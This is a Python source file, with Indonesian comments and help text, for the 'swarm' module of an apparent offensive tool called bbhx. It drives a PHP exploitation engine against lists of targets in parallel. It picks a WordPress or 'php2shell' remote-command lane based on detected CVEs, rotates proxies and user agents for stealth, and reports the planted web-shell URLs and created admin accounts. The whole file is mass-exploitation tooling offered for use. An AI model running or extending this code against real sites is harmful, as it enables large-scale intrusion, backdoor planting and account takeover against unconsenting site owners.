"""bbhx — swarm runner (hybrid Python, stdlib-only).

Jalanin engine PHP (bbhx.php) buat banyak target paralel:
  - worker pool (ThreadPoolExecutor), tiap target = subprocess engine `--json`
  - resume dari file JSONL, retry, proxy pool (rotasi per target/attempt)
  - auto-pilih lane: `stack` dulu -> WordPress pakai lane wp, PHP 8.4.26+Apache
    yang kena php2shell pakai lane php2shell (default --probe biar non-destruktif;
    kasih --cmd + --fetch buat chain penuh)
  - ringkasan akhir: ok/gagal, shell URL, akun admin yang kebikin
"""

from __future__ import annotations

import json
import os
import re
import subprocess
import sys
import time
from concurrent.futures import ThreadPoolExecutor, as_completed
from typing import Any

from .core import BBHX_VERSION, G, _out, col

SWARM_USAGE = """bbhx swarm — jalanin engine PHP ke banyak target paralel (hybrid Python)

Pemakaian:
  python bbhx.py swarm -f targets.txt [opsi]
  python bbhx.py swarm -f targets.txt -a auto --workers 8 --jsonl hasil.jsonl
  python bbhx.py swarm -f targets.txt --lane php2shell --probe
  python bbhx.py swarm -u http://127.0.0.1:8080 -a scan --proxy 127.0.0.1:8081

Target:
  -f, --file FILE         file daftar target (satu per baris; # komentar; boleh tanpa http://)
  -u, --url URL           tambah target (boleh berulang)
  (argumen posisi non-flag juga dianggap target)

Pemilihan lane / action:
  -a, --action ACTION     action lane wp (default: auto)
  --lane LANE             auto | wp | php2shell (default: auto)
                          auto + action auto/exploit/shell: jalanin `stack` dulu ->
                            WordPress terdeteksi        -> lane wp, action auto
                            bukan WP + PHP kena php2shell (CVE-2026-109618/109619)
                              + web server apache       -> lane php2shell
                            selain itu                  -> lane wp
                          auto + action lain (scan/vuln/stack/...) -> langsung lane wp
  --probe                 paksa --probe di lane php2shell (default: probe kalau
                          --cmd dan --fetch dua-duanya gak dikasih)
  --cmd CMD               diterusin ke engine (php2shell: command remote; wp: cmd)
  --fetch URL             diterusin ke engine (php2shell: URL proof)

Eksekusi:
  -w, --workers N         jumlah worker paralel (default: 4)
  --retries N             percobaan ulang per target kalau gagal (default: 1 = sekali)
  --attempt-timeout SEC   batas waktu satu percobaan engine per target (default: 300)
  --jsonl FILE            tulis hasil per target (JSON Lines); ditimpa kecuali --resume
  --resume                skip target yang sudah sukses (ok=true) di --jsonl; yang gagal dicoba lagi
  --proxies FILE          file daftar proxy (satu per baris, # komentar); alias --proxy-file
  --proxy URL             tambah proxy langsung (boleh berulang)

Diterusin ke engine PHP:
  --timeout SEC  -U/--user LIST  -P/--pass LIST  --auto-cmd CMD  --only LIST  --skip LIST
  --stealth  --delay MS  --jitter MS  --rate N  --rotate-ua  --ua STR
  -- PHP ARGS...          argumen tambahan buat engine (mis. -- --wp-user admin --wp-pass x)

Output / lain:
  --no-color              matiin warna
  --quiet                 cuma ringkasan akhir + baris gagal
  -h, --help              bantuan ini

Exit code: 0 kalau semua target yang diproses ok (atau semua di-skip karena --resume),
1 kalau ada target gagal / argumen salah.
"""


class SwarmArgError(ValueError):
    pass


def _norm_target(t: Any) -> str:
    t = str(t if t is not None else "").strip()
    if t == "":
        return ""
    if not re.match(r"^https?://", t, re.I):
        t = "http://" + t
    return t.rstrip("/")


def _read_list_file(path: str) -> list[str]:
    if not os.path.isfile(path):
        raise SwarmArgError(f"file tidak ditemukan: {path}")
    out: list[str] = []
    with open(path, "r", encoding="utf-8", errors="replace") as fh:
        for line in fh:
            line = line.strip()
            if line == "" or line.startswith("#"):
                continue
            out.append(line)
    return out


def _need(args: list[str], i: int, opt: str) -> tuple[str, int]:
    if i + 1 >= len(args):
        raise SwarmArgError(f"opsi {opt} butuh nilai")
    return args[i + 1], i + 1


def _int_opt(v: str, opt: str, min_v: int = 0) -> int:
    try:
        n = int(v)
    except ValueError:
        raise SwarmArgError(f"opsi {opt} harus angka: {v}")
    if n < min_v:
        raise SwarmArgError(f"opsi {opt} minimal {min_v}: {v}")
    return n


def parse_swarm_args(argv: list[str]) -> dict[str, Any]:
    opts: dict[str, Any] = {
        "targets": [], "files": [], "action": "auto", "lane": "auto", "workers": 4,
        "jsonl": None, "resume": False, "proxies": [], "proxy_files": [],
        "retries": 1, "attempt_timeout": 300, "engine_timeout": None,
        "users": [], "pass": [], "cmd": None, "fetch": None, "probe": False,
        "auto_cmd": None, "only": None, "skip": None,
        "stealth": False, "delay": None, "jitter": None, "rate": None,
        "rotate_ua": False, "ua": None,
        "passthru": [], "quiet": False, "color": True, "help": False,
    }
    args = list(argv)
    while args and args[0] in ("--no-color", "--debug"):
        if args[0] == "--no-color":
            opts["color"] = False
        args.pop(0)
    if args and args[0] == "swarm":
        args.pop(0)

    i = 0
    while i < len(args):
        a = args[i]
        if a in ("-h", "--help"):
            opts["help"] = True
        elif a in ("-f", "--file"):
            v, i = _need(args, i, a); opts["files"].append(v)
        elif a in ("-u", "--url"):
            v, i = _need(args, i, a); opts["targets"].append(v)
        elif a in ("-a", "--action"):
            v, i = _need(args, i, a); opts["action"] = v.strip().lower() or "auto"
        elif a == "--lane":
            v, i = _need(args, i, a); v = v.strip().lower()
            if v not in ("auto", "wp", "php2shell"):
                raise SwarmArgError(f"--lane harus auto|wp|php2shell: {v}")
            opts["lane"] = v
        elif a in ("-w", "--workers"):
            v, i = _need(args, i, a); opts["workers"] = _int_opt(v, a, 1)
        elif a == "--jsonl":
            v, i = _need(args, i, a); opts["jsonl"] = v
        elif a == "--resume":
            opts["resume"] = True
        elif a in ("--proxies", "--proxy-file"):
            v, i = _need(args, i, a); opts["proxy_files"].append(v)
        elif a == "--proxy":
            v, i = _need(args, i, a); opts["proxies"].append(v)
        elif a == "--retries":
            v, i = _need(args, i, a); opts["retries"] = _int_opt(v, a, 1)
        elif a == "--attempt-timeout":
            v, i = _need(args, i, a); opts["attempt_timeout"] = _int_opt(v, a, 1)
        elif a == "--timeout":
            v, i = _need(args, i, a); opts["engine_timeout"] = _int_opt(v, a, 1)
        elif a in ("-U", "--user"):
            v, i = _need(args, i, a); opts["users"].append(v)
        elif a in ("-P", "--pass"):
            v, i = _need(args, i, a); opts["pass"].append(v)
        elif a == "--cmd":
            v, i = _need(args, i, a); opts["cmd"] = v
        elif a == "--fetch":
            v, i = _need(args, i, a); opts["fetch"] = v
        elif a == "--probe":
            opts["probe"] = True
        elif a == "--auto-cmd":
            v, i = _need(args, i, a); opts["auto_cmd"] = v
        elif a == "--only":
            v, i = _need(args, i, a); opts["only"] = v
        elif a == "--skip":
            v, i = _need(args, i, a); opts["skip"] = v
        elif a == "--stealth":
            opts["stealth"] = True
        elif a == "--delay":
            v, i = _need(args, i, a); opts["delay"] = _int_opt(v, a, 0)
        elif a == "--jitter":
            v, i = _need(args, i, a); opts["jitter"] = _int_opt(v, a, 0)
        elif a == "--rate":
            v, i = _need(args, i, a); opts["rate"] = _int_opt(v, a, 0)
        elif a == "--rotate-ua":
            opts["rotate_ua"] = True
        elif a == "--ua":
            v, i = _need(args, i, a); opts["ua"] = v
        elif a in ("--no-color", "--debug"):
            if a == "--no-color":
                opts["color"] = False
        elif a == "--quiet":
            opts["quiet"] = True
        elif a == "--":
            opts["passthru"] = list(args[i + 1:])
            break
        elif a.startswith("-"):
            raise SwarmArgError(f"opsi swarm gak dikenal: {a}")
        else:
            opts["targets"].append(a)
        i += 1
    return opts


# ------------------------------------------------------------------ lane pick (pure, testable)
def swarm_choose_lane(stack_json: Any) -> tuple[str, dict[str, Any]]:
    """Dari JSON action `stack` -> ('wp' | 'php2shell', info)."""
    j = stack_json if isinstance(stack_json, dict) else {}
    st = j.get("stack") if isinstance(j.get("stack"), dict) else {}
    is_wp = bool(st.get("is_wp"))
    server = st.get("server") if isinstance(st.get("server"), dict) else {}
    product = str(server.get("product") or "").lower()
    hits = j.get("stack_hits") if isinstance(j.get("stack_hits"), list) else []
    php_vuln = False
    for h in hits:
        if not isinstance(h, dict):
            continue
        if h.get("component") != "php" or h.get("unknown_version"):
            continue
        cve = str(h.get("cve") or "")
        if "CVE-2026-109618" in cve or "CVE-2026-109619" in cve:
            php_vuln = True
            break
    info = {
        "is_wp": is_wp,
        "wp_version": st.get("wp_version"),
        "php_version": st.get("php_version"),
        "server": product,
        "php2shell_vuln": php_vuln,
    }
    if is_wp:
        return "wp", info
    if php_vuln and product == "apache":
        return "php2shell", info
    return "wp", info


def _mask_proxy(proxy: Any) -> str | None:
    p = str(proxy or "")
    if p == "":
        return None
    m = re.match(r"^([a-z0-9]+://)([^/@:]+):([^/@]*)@(.+)$", p, re.I)
    if m:
        return m.group(1) + m.group(2) + ":***@" + m.group(4)
    return p


def _engine_common(opts: dict[str, Any], proxy: str | None) -> list[str]:
    a: list[str] = ["--json"]
    if opts["engine_timeout"] is not None:
        a += ["--timeout", str(opts["engine_timeout"])]
    if proxy:
        a += ["--proxy", proxy]
    if opts["stealth"]:
        a.append("--stealth")
    if opts["delay"] is not None:
        a += ["--delay", str(opts["delay"])]
    if opts["jitter"] is not None:
        a += ["--jitter", str(opts["jitter"])]
    if opts["rate"] is not None:
        a += ["--rate", str(opts["rate"])]
    if opts["rotate_ua"]:
        a.append("--rotate-ua")
    if opts["ua"] is not None:
        a += ["--ua", str(opts["ua"])]
    for u in opts["users"]:
        a += ["-U", str(u)]
    for p in opts["pass"]:
        a += ["-P", str(p)]
    if opts["cmd"] is not None:
        a += ["--cmd", str(opts["cmd"])]
    if opts["fetch"] is not None:
        a += ["--fetch", str(opts["fetch"])]
    if opts["auto_cmd"] is not None:
        a += ["--auto-cmd", str(opts["auto_cmd"])]
    if opts["only"] is not None:
        a += ["--only", str(opts["only"])]
    if opts["skip"] is not None:
        a += ["--skip", str(opts["skip"])]
    a += list(opts["passthru"])
    return a


def _run_engine(root: str, args: list[str], timeout: int) -> dict[str, Any]:
    cmd = [sys.executable, os.path.join(root, "bbhx.py")] + args
    t0 = time.time()
    try:
        cp = subprocess.run(cmd, cwd=root, capture_output=True, timeout=timeout)
        out = (cp.stdout or b"").decode("utf-8", errors="replace")
        err = (cp.stderr or b"").decode("utf-8", errors="replace")
        rc = int(cp.returncode)
    except subprocess.TimeoutExpired as ex:
        out = (ex.stdout or b"").decode("utf-8", errors="replace") if isinstance(ex.stdout, (bytes, bytearray)) else (ex.stdout or "")
        err = "timeout %ss" % timeout
        rc = 124
    except Exception as ex:
        out, err, rc = "", str(ex), 127
    j = None
    if out.strip():
        try:
            parsed = json.loads(out)
            if isinstance(parsed, dict):
                j = parsed
        except Exception:
            j = None
    wall_ms = int((time.time() - t0) * 1000)
    return {"exit": rc, "json": j, "stdout": out, "stderr": err, "wall_ms": wall_ms}


def _run_attempt(root: str, target: str, opts: dict[str, Any], proxy: str | None) -> dict[str, Any]:
    lane = opts["lane"]
    action = opts["action"] or "auto"
    common = _engine_common(opts, proxy)
    extra: dict[str, Any] = {}

    def _result(lane_used: str, action_used: str, r: dict[str, Any]) -> dict[str, Any]:
        j = r["json"]
        rc = int(r["exit"])
        ok = bool(rc == 0 and isinstance(j, dict) and j.get("ok") is True)
        err = None
        if not ok:
            if isinstance(j, dict) and j.get("error"):
                err = str(j["error"])
            elif r.get("stderr"):
                err = r["stderr"].strip().splitlines()[-1][:300]
            elif r.get("stdout"):
                err = r["stdout"].strip()[:300]
            else:
                err = "exit %s tanpa JSON" % rc
        masked = None
        if isinstance(j, dict) and isinstance(j.get("http"), dict):
            masked = j["http"].get("proxy")
        if masked is None and proxy:
            masked = _mask_proxy(proxy)
        d: dict[str, Any] = {
            "target": target, "lane": lane_used, "action": action_used,
            "ok": ok, "exit": rc, "proxy": masked, "error": err,
            "elapsed_ms": int((j or {}).get("elapsed_ms") or r.get("wall_ms") or 0) if isinstance(j, dict) else int(r.get("wall_ms") or 0),
            "engine": j,
        }
        if not isinstance(j, dict):
            d["stderr"] = (r.get("stderr") or "")[-400:]
        d.update(extra)
        return d

    if lane == "auto":
        if action in ("auto", "exploit", "shell"):
            st = _run_engine(root, ["wp", "-u", target, "stack"] + common, opts["attempt_timeout"])
            sj = st["json"]
            if not isinstance(sj, dict):
                return _result("wp", "stack", st)
            try:
                home_code = int(sj.get("home_code") or 0)
            except Exception:
                home_code = 0
            if home_code == 0:
                # target gak bisa dihubungi -> jangan lanjut action
                if sj.get("ok") is True:
                    sj = dict(sj)
                    sj["ok"] = False
                st = dict(st); st["json"] = sj; st["exit"] = st["exit"] or 1
                return _result("wp", "stack", st)
            chosen, info = swarm_choose_lane(sj)
            extra["stack_decision"] = info
            if chosen == "php2shell":
                args = ["php2shell", "-u", target] + common
                if opts["probe"] or (opts["cmd"] is None and opts["fetch"] is None):
                    args.append("--probe")
                return _result("php2shell", "php2shell", _run_engine(root, args, opts["attempt_timeout"]))
            res = _result("wp", action, _run_engine(root, ["wp", "-u", target, action] + common, opts["attempt_timeout"]))
            # fallback cross-lane: WP gagal, tapi stack bilang PHP+Apache kena php2shell -> coba jalur itu
            if not res["ok"] and info.get("php2shell_vuln") and info.get("server") == "apache":
                args = ["php2shell", "-u", target] + common
                if opts["probe"] or (opts["cmd"] is None and opts["fetch"] is None):
                    args.append("--probe")
                extra["fallback_from"] = "wp"
                return _result("php2shell", "php2shell", _run_engine(root, args, opts["attempt_timeout"]))
            return res
        lane = "wp"

    if lane == "php2shell":
        args = ["php2shell", "-u", target] + common
        if opts["probe"] or (opts["cmd"] is None and opts["fetch"] is None):
            args.append("--probe")
        return _result("php2shell", "php2shell", _run_engine(root, args, opts["attempt_timeout"]))

    return _result("wp", action, _run_engine(root, ["wp", "-u", target, action] + common, opts["attempt_timeout"]))


def _run_target(root: str, target: str, idx: int, opts: dict[str, Any]) -> dict[str, Any]:
    last: dict[str, Any] | None = None
    history: list[dict[str, Any]] = []
    for attempt in range(1, int(opts["retries"]) + 1):
        proxies = opts["proxies"]
        proxy = proxies[(idx + attempt - 1) % len(proxies)] if proxies else None
        last = _run_attempt(root, target, opts, proxy)
        last["attempts"] = attempt
        history.append({
            "attempt": attempt, "proxy": last.get("proxy"), "ok": bool(last.get("ok")),
            "error": last.get("error"), "elapsed_ms": int(last.get("elapsed_ms") or 0),
            "lane": last.get("lane"), "action": last.get("action"),
        })
        if last["ok"]:
            break
    if last is not None:
        last["attempt_history"] = history
        return last
    return {"target": target, "lane": opts["lane"], "action": opts["action"],
            "ok": False, "exit": 1, "attempts": 0, "proxy": None,
            "error": "tidak ada percobaan", "elapsed_ms": 0, "engine": None,
            "attempt_history": history}


# ------------------------------------------------------------------ resume / findings
def _load_done_targets(path: str) -> set[str]:
    """Target yang sudah sukses (ok=true) di JSONL --resume; yang gagal tetap dicoba lagi."""
    done: set[str] = set()
    if not path or not os.path.isfile(path):
        return done
    try:
        with open(path, "r", encoding="utf-8", errors="replace") as fh:
            for line in fh:
                line = line.strip()
                if line == "":
                    continue
                try:
                    j = json.loads(line)
                except Exception:
                    continue
                if isinstance(j, dict) and j.get("target") and j.get("ok") is True:
                    done.add(str(j["target"]))
    except OSError:
        pass
    return done


def extract_vuln_targets(results: list[dict[str, Any]]) -> list[tuple[str, int, str]]:
    """Target yang punya hit vuln (vuln_hits / stack_hits) -> (target, jumlah, ringkasan slug/CVE)."""
    out: list[tuple[str, int, str]] = []
    seen: set[str] = set()
    for r in results:
        target = str(r.get("target") or "")
        j = r.get("engine")
        if not isinstance(j, dict) or target in seen:
            continue
        hits = j.get("vuln_hits")
        if not isinstance(hits, list) or not hits:
            hits = j.get("stack_hits")
        if not isinstance(hits, list) or not hits:
            continue
        seen.add(target)
        samples: list[str] = []
        for h in hits:
            if not isinstance(h, dict):
                continue
            s = str(h.get("id") or h.get("target") or h.get("slug") or "").strip()
            cve = str(h.get("cve") or "").split(",")[0].strip()
            lab = (s + (" " + cve if cve and cve not in s else "")).strip()
            if lab and lab not in samples:
                samples.append(lab)
            if len(samples) >= 3:
                break
        out.append((target, len(hits), ", ".join(samples)))
    return out


def proxy_usage_stats(results: list[dict[str, Any]]) -> list[dict[str, Any]]:
    """Rekap pemakaian proxy (termasuk attempt yang di-retry): attempts, ok, fail, target unik."""
    stats: dict[str, dict[str, Any]] = {}

    def add(px: Any, ok: bool, target: str) -> None:
        if not px:
            return
        s = stats.setdefault(str(px), {"proxy": str(px), "attempts": 0, "ok": 0, "fail": 0, "targets": set()})
        s["attempts"] += 1
        s["ok" if ok else "fail"] += 1
        s["targets"].add(target)

    for r in results:
        target = str(r.get("target") or "")
        hist = r.get("attempt_history")
        if isinstance(hist, list) and hist:
            for h in hist:
                if isinstance(h, dict):
                    add(h.get("proxy"), bool(h.get("ok")), target)
        else:
            add(r.get("proxy"), bool(r.get("ok")), target)
    out = []
    for s in stats.values():
        s2 = dict(s)
        s2["targets"] = len(s["targets"])
        out.append(s2)
    out.sort(key=lambda x: (-x["fail"], x["proxy"]))
    return out


def extract_findings(results: list[dict[str, Any]]) -> tuple[list[tuple[str, str]], list[tuple[str, str]]]:
    shells: list[tuple[str, str]] = []
    admins: list[tuple[str, str]] = []
    seen_s: set[tuple[str, str]] = set()
    seen_a: set[tuple[str, str]] = set()
    for r in results:
        target = str(r.get("target") or "")
        j = r.get("engine")
        if not isinstance(j, dict):
            continue

        def walk(o: Any, depth: int = 0) -> None:
            if depth > 6:
                return
            if isinstance(o, dict):
                for k, v in o.items():
                    if k == "shell":
                        u = None
                        if isinstance(v, dict) and isinstance(v.get("url"), str):
                            u = v["url"]
                        elif isinstance(v, str) and v.startswith("http"):
                            u = v
                        if u and (target, u) not in seen_s:
                            seen_s.add((target, u))
                            shells.append((target, u))
                    elif isinstance(v, (dict, list)):
                        walk(v, depth + 1)
            elif isinstance(o, list):
                for x in o:
                    walk(x, depth + 1)

        walk(j)
        wa = j.get("wpadmin")
        if isinstance(wa, dict) and wa.get("user_login"):
            key = (target, str(wa["user_login"]))
            if key not in seen_a:
                seen_a.add(key)
                admins.append(key)
        w2 = j.get("wp2shell")
        if isinstance(w2, dict) and w2.get("user"):
            key = (target, str(w2["user"]))
            if key not in seen_a:
                seen_a.add(key)
                admins.append(key)
    return shells, admins


# ------------------------------------------------------------------ main runner
def run_swarm(argv: list[str], root: str) -> int:
    try:
        opts = parse_swarm_args(argv)
    except SwarmArgError as e:
        sys.stderr.write("swarm: " + str(e) + "\n\n" + SWARM_USAGE)
        return 1
    if opts["help"]:
        _out(SWARM_USAGE)
        return 0

    G["json"] = False
    G["color"] = bool(opts["color"]) and ("NO_COLOR" not in os.environ)
    G["debug"] = False

    try:
        for f in opts["files"]:
            opts["targets"].extend(_read_list_file(f))
        for f in opts["proxy_files"]:
            opts["proxies"].extend(_read_list_file(f))
    except SwarmArgError as e:
        sys.stderr.write("swarm: " + str(e) + "\n")
        return 1

    targets: list[str] = []
    seen: set[str] = set()
    for t in opts["targets"]:
        nt = _norm_target(t)
        if nt and nt not in seen:
            seen.add(nt)
            targets.append(nt)
    if not targets:
        sys.stderr.write("swarm: gak ada target (pakai -f targets.txt atau -u URL)\n")
        return 1
    # dedupe proxy list
    proxies: list[str] = []
    pseen: set[str] = set()
    for p in opts["proxies"]:
        p = str(p).strip()
        if p and p not in pseen:
            pseen.add(p)
            proxies.append(p)
    opts["proxies"] = proxies

    done_before = _load_done_targets(opts["jsonl"]) if (opts["resume"] and opts["jsonl"]) else set()
    todo = [(idx, t) for idx, t in enumerate(targets) if t not in done_before]
    skipped = len(targets) - len(todo)
    if skipped and not opts["quiet"]:
        _out(col("  [*] ", "c") + f"resume: skip {skipped} target yang sudah ada di {opts['jsonl']}\n")

    fh = None
    if opts["jsonl"]:
        parent = os.path.dirname(os.path.abspath(opts["jsonl"]))
        if parent and not os.path.isdir(parent):
            try:
                os.makedirs(parent, exist_ok=True)
            except OSError:
                pass
        mode = "a" if (opts["resume"] and os.path.isfile(opts["jsonl"])) else "w"
        try:
            fh = open(opts["jsonl"], mode, encoding="utf-8")
        except OSError as e:
            sys.stderr.write(f"swarm: gagal buka --jsonl {opts['jsonl']}: {e}\n")
            return 1

    if not opts["quiet"]:
        _out("\n" + col("  ▓▒░ ", "R") + col("SWARM", "toxic") + col(" ░▒▓ ", "R")
             + f"{len(todo)} target · lane={opts['lane']} · action={opts['action']} · workers={opts['workers']}"
             + (f" · proxy={len(proxies)}" if proxies else "")
             + (f" · retries={opts['retries']}" if opts["retries"] > 1 else "") + "\n\n")

    t0 = time.time()
    results: list[dict[str, Any]] = []
    failed = 0
    done = 0
    total = len(todo)
    try:
        if todo:
            with ThreadPoolExecutor(max_workers=int(opts["workers"])) as ex:
                futs = {ex.submit(_run_target, root, t, idx, opts): (idx, t) for idx, t in todo}
                for fut in as_completed(futs):
                    res = fut.result()
                    done += 1
                    results.append(res)
                    if not res["ok"]:
                        failed += 1
                    if fh is not None:
                        fh.write(json.dumps(res, ensure_ascii=False) + "\n")
                        fh.flush()
                    if not opts["quiet"] or not res["ok"]:
                        tag = col("  [+] ", "g") if res["ok"] else col("  [-] ", "r")
                        extra = f" lane={res['lane']} action={res['action']}"
                        if res.get("fallback_from"):
                            extra += f" (fallback dari {res['fallback_from']})"
                        if res.get("attempts", 1) > 1:
                            extra += f" attempt={res['attempts']}"
                        if res.get("proxy"):
                            extra += f" proxy={res['proxy']}"
                        if res["ok"]:
                            msg = f"[{done}/{total}] {res['target']}{extra} ({int(res.get('elapsed_ms') or 0)}ms)"
                            _out(tag + col(msg, "toxic") + "\n")
                        else:
                            msg = f"[{done}/{total}] {res['target']}{extra} — {res.get('error')}"
                            _out(tag + col(msg, "r") + "\n")
                    sys.stdout.flush()
    finally:
        if fh is not None:
            fh.close()

    secs = time.time() - t0
    ok_n = sum(1 for r in results if r.get("ok"))
    shells, admins = extract_findings(results)
    vulns = extract_vuln_targets(results)
    pstats = proxy_usage_stats(results)
    _out("\n" + col("  ▓▒░ ", "R") + col("SWARM SELESAI", "toxic") + col(" ░▒▓ ", "R")
         + f"total={len(targets)} diproses={len(results)} ok={ok_n} gagal={failed} skip={skipped} ({secs:.1f} dtk)\n")
    for target, url in shells:
        _out("    shell  " + target + " -> " + url + "\n")
    for target, login in admins:
        _out("    admin  " + target + " -> " + login + "\n")
    for target, n, sample in vulns:
        _out("    vuln   " + target + " -> " + str(n) + " hit" + (" (" + sample + ")" if sample else "") + "\n")
    for ps in pstats:
        _out("    proxy  " + ps["proxy"] + f" -> ok={ps['ok']} gagal={ps['fail']} attempt={ps['attempts']}\n")
    if fh is not None:
        _out("    jsonl  " + os.path.abspath(opts["jsonl"]) + "\n")
    sys.stdout.flush()

    if total == 0 and skipped > 0:
        return 0
    return 0 if failed == 0 else 1
